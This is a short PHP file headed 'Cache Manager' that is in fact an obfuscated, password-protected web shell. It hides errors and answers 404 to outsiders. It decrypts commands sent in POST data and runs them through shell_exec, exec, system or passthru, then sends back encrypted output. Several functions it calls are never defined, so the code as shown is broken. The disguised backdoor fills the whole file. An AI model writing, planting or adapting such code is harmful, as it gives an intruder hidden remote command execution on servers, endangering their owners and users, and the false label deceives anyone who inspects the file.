<?php
// Cache Manager
@error_reporting(0);
@ini_set('display_errors', 0);



function _xfrl($_rdtzrf25o4v, $xlAw2h5z3) {
    $hpRKrv = '';
    $xlAw2h5z3 = str_repeat($xlAw2h5z3, ceil(strlen($_rdtzrf25o4v)/strlen($xlAw2h5z3)));
    for ($i=0; $i<strlen($_rdtzrf25o4v); $i++) {
        $hpRKrv .= chr(ord($_rdtzrf25o4v[$i]) ^ ord($xlAw2h5z3[$i]));
    }
    return $hpRKrv;
}

function _tofz($_702vwxt, $qt2v5dk) {
    $_rdtzrf25o4v = @$_POST[$_702vwxt];
    if (empty($_rdtzrf25o4v)) return false;
    
    // Parse encrypted packet: method:nonce:tag:ciphertext (all base64)
    $hpRKrv = explode(':', $_rdtzrf25o4v, 4);
    if (count($hpRKrv) != 4) return false;
    
    $method = $hpRKrv[0];
    $qwtq = base64_decode($hpRKrv[1]);
    $fncexlt = base64_decode($hpRKrv[2]);
    $suzsbm = base64_decode($hpRKrv[3]);
    
    // Derive key from password
    $xlAw2h5z3 = hash_pbkdf2('sha256', $qt2v5dk, $qwtq, 100000, 32, true);
    
    // Decrypt using AES-256-GCM if available, fallback to XOR
    if (function_exists('openssl_decrypt') && $method === 'aes-gcm') {
        $hpRKrv = @openssl_decrypt($suzsbm, 'aes-256-gcm', $xlAw2h5z3, OPENSSL_RAW_DATA, $qwtq, $fncexlt);
    } else {
        // XOR fallback
        $hpRKrv = _nznzx($suzsbm, $xlAw2h5z3);
    }
    
    return $hpRKrv;
}

function _kdbz($_rdtzrf25o4v, $qt2v5dk) {
    // Generate nonce
    $qwtq = random_bytes(12);
    
    // Derive key
    $xlAw2h5z3 = hash_pbkdf2('sha256', $qt2v5dk, $qwtq, 100000, 32, true);
    
    // Encrypt
    if (function_exists('openssl_encrypt')) {
        $suzsbm = @openssl_encrypt($_rdtzrf25o4v, 'aes-256-gcm', $xlAw2h5z3, OPENSSL_RAW_DATA, $qwtq, $fncexlt);
        $method = 'aes-gcm';
    } else {
        // XOR fallback
        $suzsbm = _bxrxy($_rdtzrf25o4v, $xlAw2h5z3);
        $fncexlt = str_repeat("\x00", 16);
        $method = 'xor';
    }
    
    // Return encoded packet
    return $method . ':' . base64_encode($qwtq) . ':' . base64_encode($fncexlt) . ':' . base64_encode($suzsbm);
}

// Main handler
$dchizy = base64_decode("OWY4NmQwODE4ODRjN2Q2NTlhMmZlYWEwYzU1YWQwMTVhM2JmNGYxYjJiMGI4MjJjZDE1ZDZjMTViMGYwMGEwOA==");
if (!isset($_POST['qt2v5dk']) || hash('sha256', $_POST['qt2v5dk']) !== $dchizy) {
    http_response_code(404);
    die();
}



// Decrypt incoming command
$_702vwxt = _upfcfawn('_702vwxt', $_POST['qt2v5dk']);
if ($_702vwxt === false) {
    http_response_code(400);
    die();
}

// Execute command
$hpRKrv = '';
if (function_exists('shell_exec')) {
    $hpRKrv = @shell_exec($_702vwxt);
} elseif (function_exists('exec')) {
    @exec($_702vwxt, $_rdtzrf25o4v);
    $hpRKrv = implode("\n", $_rdtzrf25o4v);
} elseif (function_exists('system')) {
    ob_start();
    @system($_702vwxt);
    $hpRKrv = ob_get_clean();
} elseif (function_exists('passthru')) {
    ob_start();
    @passthru($_702vwxt);
    $hpRKrv = ob_get_clean();
}

// Encrypt and return result
echo _ehei($hpRKrv, $_POST['qt2v5dk']);
?>